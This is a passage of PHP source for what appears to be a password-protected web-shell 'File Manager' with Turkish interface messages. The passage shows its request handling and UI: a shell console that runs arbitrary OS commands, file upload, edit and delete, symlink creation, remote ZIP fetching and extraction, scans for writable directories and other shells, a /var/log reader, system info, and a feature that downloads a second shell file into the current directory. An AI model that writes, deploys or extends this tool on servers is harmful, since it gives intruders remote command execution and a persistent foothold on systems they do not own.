#475569}.perm{cursor:help;font-weight:600}.perm-no{color:#475569;opacity:.55}.perm-ro{color:#94a3b8}.perm-rw{color:#4ade80}.btn-dis{opacity:.35;pointer-events:none;cursor:not-allowed}tbody td:nth-child(2),tbody td:nth-child(3),tbody td:nth-child(4){white-space:nowrap}tbody td:last-child,thead th:last-child{white-space:nowrap;text-align:right}pre{background:#0f172a;border:1px solid #334155;border-radius:8px;padding:12px;overflow:auto;color:#e2e8f0;font-family:'JetBrains Mono',ui-monospace,Consolas,monospace;font-size:12.5px}#phfm-msg{display:none;padding:10px 14px;margin-bottom:14px;border-radius:8px;border:1px solid #334155;font-weight:500;cursor:pointer}.modal{display:none;position:fixed;inset:0;background:rgba(2,6,23,.78);backdrop-filter:blur(4px);z-index:999;align-items:center;justify-content:center;padding:20px}.modal.open{display:flex}.modal-box{background:#1e293b;border:1px solid #334155;border-radius:12px;max-width:1120px;width:96%;max-height:90vh;display:flex;flex-direction:column;overflow:hidden;box-shadow:0 20px 50px rgba(0,0,0,.6)}.modal-hd{display:flex;justify-content:space-between;align-items:center;padding:12px 16px;border-bottom:1px solid #334155;background:#0f172a}.modal-hd b{font-family:'JetBrains Mono',ui-monospace,Consolas,monospace;color:#f8fafc}.modal-bd{padding:16px;overflow:auto}@media(max-width:640px){body{padding:12px}.nav a{padding:6px 9px;font-size:12px}thead th,tbody td{padding:8px 10px}}</style>";
}
if(!I()){
    $err = C("login") ? "<p style='color:#f87171;margin:0 0 10px'>Invalid password</p>" : "";
    Y("<!DOCTYPE html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'>".render_css()."</head><body><div class='login-box'><h3>File Manager</h3>".$err.F("POST", ["password"=>["pass",""], "submit"=>["login","Login"]])."</div></body></html>");
}
if(D("preview")){ list($ok, $title, $html) = preview_file(rtrim(J(), "/\\") . "/" . sanitize_path(D("preview"))); respond($ok, $title, ["html" => $html]); }
if(D("dirsize")){ $sz = dir_size(rtrim(J(), "/\\") . "/" . sanitize_path(D("dirsize"))); respond($sz !== false, $sz !== false ? $sz : "Cannot calculate size"); }
if(D("varlog")){ list($ok, $msg, $html) = list_readable_logs(); if(is_ajax()) respond($ok, $msg, ["html" => $html]); Y("<!DOCTYPE html><html><head><meta charset='utf-8'>".render_css()."</head><body><div class='wrap'>".($html ?: $msg)."</div></body></html>"); }
if(D("findshells")){ list($ok, $msg, $html) = find_shells(D("scandir") ?: J()); if(is_ajax()) respond($ok, $msg, ["html" => $html]); Y("<!DOCTYPE html><html><head><meta charset='utf-8'>".render_css()."</head><body><div class='wrap'>".($html ?: $msg)."</div></body></html>"); }
if(D("findwritable")){ list($ok, $msg, $html) = find_writable(D("scandir") ?: J()); if(is_ajax()) respond($ok, $msg, ["html" => $html]); Y("<!DOCTYPE html><html><head><meta charset='utf-8'>".render_css()."</head><body><div class='wrap'>".($html ?: $msg)."</div></body></html>"); }
if(C("fixshells")){ list($ok, $msg) = fix_shells(isset($_POST['files']) ? $_POST['files'] : []); respond($ok, $msg); }
if(C("dlshells")){ if(!download_shells(isset($_POST['files']) ? $_POST['files'] : [])) Y("Download failed"); }
if(D("sysinfo")){ $html = sys_info(); if(is_ajax()) respond(true, "System info loaded", ["html" => $html]); Y("<!DOCTYPE html><html><head><meta charset='utf-8'>".render_css()."</head><body><div class='wrap'>".$html."</div></body></html>"); }
if(D("update")){ list($ok, $msg) = self_update(); respond($ok, $msg); }
if(D("dlpfm")){ $d = fetch_url("https://raw.githubusercontent.com/cdprf/php-file-manager/main/pfm.php"); $ok = ($d !== false && strlen($d) >= 500 && strpos(ltrim($d), '<?php') === 0 && @file_put_contents(rtrim(J(), "/\\")."/pfm.php", $d) !== false); respond($ok, $ok ? "Downloaded pfm.php to ".J() : "Download pfm.php failed"); }
if(D("delete")){
    $delPath = sanitize_path(D("delete")); $fullPath = J() . "/" . $delPath;
    if(is_file($fullPath) || is_link($fullPath)){ $ok = @unlink($fullPath); respond($ok, $ok ? "Silindi: ".$delPath : "Silinemedi: ".$delPath); }
    elseif(is_dir($fullPath)){ $ok = @rmdir($fullPath); respond($ok, $ok ? "Dizin silindi: ".$delPath : "Dizin boş değil veya silinemedi: ".$delPath); }
    else respond(false, "Yol bulunamadı: ".$delPath);
}
if(D("edit")){ $editPath = sanitize_path(D("edit")); $fullPath = J() . "/" . $editPath; $back = "?path=".urlencode(J()); if(C("save")){ $ok = P($fullPath, C("edit")); $m = $ok ? "Kaydedildi: ".htmlspecialchars($editPath,ENT_QUOTES,'UTF-8') : "Kaydetme hatası: dosya/yol izinleri"; $c = $ok ? "#22c55e;background:#052e16" : "#ef4444;background:#450a0a"; Y("<!DOCTYPE html><html><head><meta charset='utf-8'><meta http-equiv='refresh' content='2;url=$back'>".render_css()."</head><body><div class='wrap'><div class='card' style='border-color:$c;color:#f8fafc'><b>$m</b> <span class='muted'>(2 sn içinde yönlendiriliyor...)</span></div></div><script>setTimeout(function(){location.href=".json_encode($back).";},2000);</script></body></html>"); } $e=O($fullPath); $e ? Y("<!DOCTYPE html><html><head><meta charset='utf-8'>".render_css()."</head><body><div class='wrap'><div class='card'><h3>Edit: ".htmlspecialchars($editPath,ENT_QUOTES,'UTF-8')."</h3>".$e."</div></div></body></html>") : Y("Dosya bulunamadı: ".$editPath); }
if(D("download")){ $dlPath = sanitize_path(D("download")); $fullPath = J() . "/" . $dlPath; if(is_file($fullPath)){ M($fullPath); exit(); } Y("File not found"); }
if(D("zip")){ $zipParam = D("zip"); $fullPath = ($zipParam === ".") ? J() : (J() . "/" . sanitize_path($zipParam)); if(!file_exists($fullPath)) Y("Yol bulunamadı: ".$zipParam); $zipResult = ZIP($fullPath); if($zipResult === false) Y("ZIP başarısız: ZipArchive mevcut değil veya izin hatası"); exit(); }
if(C("newfile")){ $ok = R(J(),C("filename")); respond($ok, $ok ? "Create: ".C("filename") : "File exists"); }
if(C("newdir")){ $ok = S(J(),C("dirname")); respond($ok, $ok ? "Create: ".C("dirname") : "Dir exists"); }
if(C("upload")){ $ok = isset($_FILES["file"]) && T(J(),$_FILES["file"]); respond($ok, $ok ? "Upload: ".$_FILES["file"]["name"] : "Upload Error"); }
if(C("symlink")){ $ok = SL(J(), C("target"), C("linkname")); respond($ok, $ok ? "Symlink created: ".C("linkname")." \xE2\x86\x92 ".C("target") : "Symlink failed (already exists or not supported)"); }
if(C("dlmanage")){ list($ok, $msg) = dl_manage(C("zipurl"), isset($_FILES["zipfile"]) ? $_FILES["zipfile"] : null); respond($ok, $msg); }
$cmdOut = null;
if(C("runcmd")){
    $cmd = (string)C("cmd"); $cwd = (string)(C("cwd") ?: J()); $timeout = max(1, min(120, (int)(C("timeout") ?: 15)));
    $cmdOut = RUN($cmd, is_dir($cwd) ? $cwd : J(), $timeout);
    if(is_ajax()) respond(true, "Command executed", ["cmd"=>$cmd, "cwd"=>is_dir($cwd)?$cwd:J(), "res"=>$cmdOut]);
}
$ui  = "<!DOCTYPE html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'>".render_css()."</head><body><div class='wrap'>";
$ui .= "<div id='phfm-msg'></div>";
$ui .= "<div class='card'><div class='row' style='justify-content:space-between;margin-bottom:10px'><h3>Shell Console</h3><div class='row'><span class='muted' style='font-size:12px'>Up/Down: history</span><button type='button' id='phfm-tclr' style='background:#334155;padding:4px 10px;font-size:12px'>Clear</button></div></div>";
$ui .= "<form method='POST' id='phfm-shell'><input type='text' id='phfm-cmd' name='cmd' autocomplete='off' placeholder='ls -la / whoami / id' value='".htmlentities((string)C('cmd'))."' style='flex:3;min-width:220px'/>";
$ui .= "<input type='text' name='cwd' placeholder='cwd (empty = current)' value='".htmlentities((string)C('cwd'))."' style='flex:1;min-width:140px'/>";
$ui .= "<input type='number' name='timeout' min='1' max='120' value='".((int)(C('timeout')?:15))."' style='width:68px;flex:none' title='timeout (s)'/>";
$ui .= "<input type='submit' name='runcmd' value='Run'/></form>";
$ui .= "<div id='phfm-term' style='margin-top:10px;display:".($cmdOut!==null?'block':'none').";padding:12px;border:1px solid #334155;border-radius:8px;background:#020617;color:#e2e8f0;font-family:ui-monospace,Consolas,monospace;font-size:12.5px;max-height:320px;overflow:auto'>";
if($cmdOut !== null){ $ui .= "<div><b>$ ".htmlentities((string)C('cmd'))."</b> <span class='muted'>(exit ".$cmdOut['code'].", ".$cmdOut['time']."s)</span></div>"; if($cmdOut['out'] !== "") $ui .= "<pre style='margin:6px 0;color:#4ade80;border:none;padding:0;background:transparent'>".htmlentities($cmdOut['out'])."</pre>"; if($cmdOut['err'] !== "") $ui .= "<pre style='margin:6px 0;color:#f87171;border:none;padding:0;background:transparent'>".htmlentities($cmdOut['err'])."</pre>"; }
$ui .= "</div></div>";
$ui .= "<div class='nav'><div class='nav-grp'>";
$ui .= H("?path=".urlencode(__DIR__), "Home").H("?path=".urlencode("/"), "/ Root").H("?path=".urlencode(U(J())), "Up")."<a href='#newfile' data-mform='newfile'>+ File</a><a href='#newdir' data-mform='newdir'>+ Dir</a><a href='#upload' data-mform='upload'>Upload</a><a href='#symlink' data-mform='symlink'>Symlink</a>".H("?zip=.&path=".urlencode(J()), "ZIP");
$ui .= (stripos(PHP_OS, "WIN")===0?V():"")."</div><div class='nav-grp'><a href='#dlmanage' data-mform='dlmanage'>DL /Manage</a>".H("?dlpfm=1&path=".urlencode(J()), "+ pfm.php").H("?findshells=1&path=".urlencode(J()), "Find Shells").H("?findwritable=1&path=".urlencode(J()), "Find Writable").H("?sysinfo=1&path=".urlencode(J()), "SysInfo").H("?varlog=1&path=".urlencode(J()), "Var Logs").H("?update=1&path=".urlencode(J()), "Update")."</div></div>";
$ui .= "<div id='phfm-sys'></div>".render_breadcrumb(J());
$ui .= "<div id='phfm-list'>".(is_dir(J())?W():"<div class='card'><h3>".htmlspecialchars(basename(J()), ENT_QUOTES, 'UTF-8')."</h3><pre>".Q(J())."</pre></div>")."</div>";
$ui .= "<div id='phfm-modal' class='modal'><div class='modal-box'><div class='modal-hd'><b id='phfm-mt'>Preview</b><button type='button' id='phfm-mc' style='background:#334155;padding:4px 10px'>X</button></div><div id='phfm-mb' class='modal-bd'></div></div></div>";
$ui .= "<script>
(function(){
  var msgBox=document.getElementById('phfm-msg'),modal=document.getElementById('phfm-modal'),mTitle=document.getElementById('phfm-mt'),mBody=document.getElementById('phfm-mb'),term=document.getElementById('phfm-term'),cmdIn=document.getElementById('phfm-cmd'),hist=[],hIdx=0,mTmr=0,msgTmr=0;
  function esc(s){ return String(s).replace(/[&<>\"']/g,function(c){ return {'&':'&amp;','<':'&lt;','>':'&gt;','\"':'&quot;',\"'\":'&#39;'}[c]; }); }
  function showMsg(ok,text){ clearTimeout(msgTmr); msgBox.style.display='block'; msgBox.style.background=ok?'#052e16':'#450a0a'; msgBox.style.borderColor=ok?'#22c55e':'#ef4444'; msgBox.style.color='#f8fafc'; msgBox.textContent=text; msgTmr=setTimeout(function(){msgBox.style.display='none';},4000); }
  if(msgBox) msgBox.onclick=function(){ msgBox.style.display='none'; };
  function closeModal(){ clearTimeout(mTmr); if(modal) modal.classList.remove('open'); }
  function openModal(title,html,ms){ clearTimeout(mTmr); if(modal){ mTitle.textContent=title; mBody.innerHTML=html; modal.classList.add('open'); if(ms) mTmr=setTimeout(closeModal,ms); } }
  function showWarns(w){ if(w&&w.length) openModal('Warning','<pre style=\"color:#fbbf24;border-color:#78350f;margin:0\">'+w.map(esc).join('\\n')+'</pre>',2000); }
  showWarns(".json_encode($GLOBALS['phfm_warns']).");
  function refreshList(){ return fetch(location.href,{credentials:'same-origin'}).then(function(r){return r.text();}).then(function(html){ var doc=new DOMParser().parseFromString(html,'text/html'),n=doc.getElementById('phfm-list'),c=document.getElementById('phfm-list'); if(n&&c) c.innerHTML=n.innerHTML; }); }
  var mForms={
    newfile:{t:'Create File',h:".json_encode(F("POST",["text"=>["filename","","flex:1"],"submit"=>["newfile","Create"]]))."},
    newdir:{t:'Create Directory',h:".json_encode(F("POST",["text"=>["dirname","","flex:1"],"submit"=>["newdir","Create"]]))."},
    upload:{t:'Upload File',h:".json_encode(F("POST",["file"=>"file","submit"=>["upload","Upload"]],"multipart/form-data"))."},
    symlink:{t:'Create Symlink',h:".json_encode("<form method='POST'>".csrf_token_field().E("text","target","","").E("text","linkname","","").E("submit","symlink","Create Symlink")."</form>")."},
    dlmanage:{t:'Upload or Download ZIP to /manage',h:".json_encode("<form method='POST' enctype='multipart/form-data'>".csrf_token_field()."<input type='file' name='zipfile' accept='.zip'/><input type='text' name='zipurl' placeholder='or remote ZIP URL (https://...)' style='flex:1;min-width:180px'/>".E("submit","dlmanage","Extract to /manage")."</form>")."}
  };
  if(document.getElementById('phfm-mc')) document.getElementById('phfm-mc').onclick=closeModal;
  if(document.getElementById('phfm-tclr')) document.getElementById('phfm-tclr').onclick=function(){ term.innerHTML=''; term.style.display='none'; };
  if(modal) modal.onclick=function(e){ if(e.target===modal) closeModal(); };
  document.addEventListener('keydown',function(e){ if(e.key==='Escape') closeModal(); });
  if(cmdIn) cmdIn.addEventListener('keydown',function(e){
    if(e.key==='ArrowUp'&&hIdx>0){ e.preventDefault(); cmdIn.value=hist[--hIdx]; }
    else if(e.key==='ArrowDown'){ e.preventDefault(); cmdIn.value=hIdx<hist.length-1?hist[++hIdx]:(hIdx=hist.length,''); }
  });
  document.addEventListener('click',function(e){
    var mf=e.target.closest('a[data-mform]');
    if(mf){ e.preventDefault(); var cfg=mForms[mf.getAttribute('data-mform')]; if(cfg){ openModal(cfg.t,cfg.h); var inp=mBody.querySelector('input:not([type=hidden])'); if(inp) inp.focus(); } return; }
    var prv=e.target.closest('a[href*=\"?preview=\"]');
    if(prv){ e.preventDefault(); fetch(prv.href+'&ajax=1',{headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ if(res.ok) openModal(res.msg,res.html); else showMsg(false,res.msg||'Önizleme açılamadı'); }).catch(function(){ showMsg(false,'Önizleme alınamadı'); }); return; }
    var dsz=e.target.closest('a[href*=\"?dirsize=\"]');
    if(dsz){ e.preventDefault(); var td=dsz.closest('td'); dsz.textContent='...'; fetch(dsz.href+'&ajax=1',{headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ if(res.ok&&td){ td.textContent=res.msg; td.className='muted'; } else showMsg(false,res.msg||'Hesaplanamadı'); }).catch(function(){ dsz.textContent='Calc'; showMsg(false,'Boyut hesaplanamadı'); }); return; }
    var pnl=e.target.closest('a[href*=\"?sysinfo=\"],a[href*=\"?varlog=\"],a[href*=\"?findshells=\"],a[href*=\"?findwritable=\"]');
    if(pnl){ e.preventDefault(); var box=document.getElementById('phfm-sys'); if(box&&box.innerHTML!==''&&box.getAttribute('data-src')===pnl.href){ box.innerHTML=''; return; } fetch(pnl.href+(pnl.href.indexOf('?')===-1?'?':'&')+'ajax=1',{headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ if(res.ok&&res.html&&box){ box.setAttribute('data-src',pnl.href); box.innerHTML=res.html; } else showMsg(false,res.msg||'Hata'); }).catch(function(){ showMsg(false,'Veri alınamadı'); }); return; }
    var fw=e.target.closest('button.phfm-fwgo'); if(fw){ var f=document.getElementById('phfm-fwform'); if(f&&f.scandir){ f.scandir.value=fw.getAttribute('data-dir'); f.dispatchEvent(new Event('submit',{cancelable:true,bubbles:true})); } return; }
    var upd=e.target.closest('a[href*=\"?update=\"]'); if(upd){ e.preventDefault(); if(!confirm('GitHub üzerinden güncellensin mi?')) return; fetch(upd.href+(upd.href.indexOf('?')===-1?'?':'&')+'ajax=1',{headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ showMsg(res.ok,res.msg); if(res.ok&&res.msg.indexOf('Updated')===0) setTimeout(function(){location.reload();},1000); }).catch(function(){ showMsg(false,'Güncelleme isteği başarısız'); }); return; }
    var dlp=e.target.closest('a[href*=\"?dlpfm=\"]'); if(dlp){ e.preventDefault(); fetch(dlp.href+(dlp.href.indexOf('?')===-1?'?':'&')+'ajax=1',{headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ showMsg(res.ok,res.msg); if(res.ok) refreshList(); }).catch(function(){ showMsg(false,'İndirme başarısız'); }); return; }
    var fx=e.target.closest('a.phfm-fix1'); if(fx){ e.preventDefault(); if(!confirm('Bu dosyadaki tehlikeli çağrılar etkisizleştirilsin mi?')) return; var fd=new FormData(); fd.append('files[]',fx.getAttribute('data-file')); fd.append('fixshells','1'); fd.append('ajax','1'); fetch(location.href,{method:'POST',body:fd,headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ showMsg(res.ok,res.msg); if(res.ok){ var tr=fx.closest('tr'); if(tr) tr.remove(); } }).catch(function(){ showMsg(false,'İşlem başarısız'); }); return; }
    var a=e.target.closest('a[href*=\"?delete=\"]'); if(!a) return; e.preventDefault(); if(!confirm('Silmek istediğinize emin misiniz?')) return;
    fetch(a.href+(a.href.indexOf('?')===-1?'?':'&')+'ajax=1',{headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ showMsg(res.ok,res.msg); if(res.ok){ var tr=a.closest('tr'); if(tr) tr.remove(); } }).catch(function(){ showMsg(false,'İstek başarısız'); });
  });
  document.addEventListener('submit',function(e){
    var form=e.target; if(!form) return;
    if(form.id==='phfm-shell'){
      e.preventDefault(); var fd=new FormData(form); fd.append('runcmd','Run'); fd.append('ajax','1');
      var cval=cmdIn.value.trim(); if(cval&&(hist.length===0||hist[hist.length-1]!==cval)){ hist.push(cval); hIdx=hist.length; }
      fetch(location.href,{method:'POST',body:fd,headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){
        if(!res.ok||!res.res){ showMsg(false,res.msg||'Komut hatası'); return; }
        var r=res.res; term.style.display='block';
        var blk='<div style=\"margin-bottom:10px;padding-bottom:8px;border-bottom:1px solid #1e293b\"><div><b>$ '+esc(res.cmd)+'</b> <span class=\"muted\">('+esc(res.cwd)+' | exit '+r.code+' | '+r.time+'s)</span></div>';
        if(r.out) blk+='<pre style=\"margin:4px 0;color:#4ade80;border:none;padding:0;background:transparent\">'+esc(r.out)+'</pre>';
        if(r.err) blk+='<pre style=\"margin:4px 0;color:#f87171;border:none;padding:0;background:transparent\">'+esc(r.err)+'</pre>';
        if(!r.out&&!r.err) blk+='<div class=\"muted\">(no output)</div>';
        term.innerHTML+=blk+'</div>'; term.scrollTop=term.scrollHeight; cmdIn.value='';
      }).catch(function(){ showMsg(false,'Komut çalıştırılamadı'); });
      return;
    }
    if(form.id==='phfm-fsform'||form.id==='phfm-fwform'){
      e.preventDefault(); var box=document.getElementById('phfm-sys'),sc=form.scandir?form.scandir.value:'',ep=form.id==='phfm-fwform'?'findwritable':'findshells';
      fetch('?'+ep+'=1&scandir='+encodeURIComponent(sc)+'&ajax=1',{headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ if(res.warns) showWarns(res.warns); if(res.ok&&res.html&&box) box.innerHTML=res.html; else showMsg(false,res.msg||'Tarama hatası'); }).catch(function(){ showMsg(false,'Tarama başarısız'); });
      return;
    }
    if(form.id==='phfm-fsact'){
      var sub=e.submitter||form.querySelector('button[type=\"submit\"]');
      if(!form.querySelector('input[name=\"files[]\"]:checked')){ e.preventDefault(); showMsg(false,'Dosya seçilmedi'); return; }
      if(sub&&sub.name==='dlshells') return;
      e.preventDefault(); if(!confirm('Seçili dosyalardaki tehlikeli çağrılar etkisizleştirilsin mi?')) return;
      var fd=new FormData(form); fd.append('fixshells','1'); fd.append('ajax','1');
      fetch(location.href,{method:'POST',body:fd,headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ if(res.warns) showWarns(res.warns); showMsg(res.ok,res.msg); }).catch(function(){ showMsg(false,'İşlem başarısız'); });
      return;
    }
    e.preventDefault(); var fd=new FormData(form),sub=e.submitter||form.querySelector('input[type=\"submit\"],button[type=\"submit\"]');
    if(sub&&sub.name&&!fd.has(sub.name)) fd.append(sub.name,sub.value||'1'); fd.append('ajax','1');
    fetch(location.href,{method:'POST',body:fd,headers:{'X-Requested-With':'XMLHttpRequest'},credentials:'same-origin'}).then(function(r){return r.json();}).then(function(res){ showMsg(res.ok,res.msg); if(res.ok){ closeModal(); refreshList(); } }).catch(function(){ showMsg(false,'İstek başarısız'); });
  });
})();
</script>";
$ui .= "</div></body></html>";
echo $ui;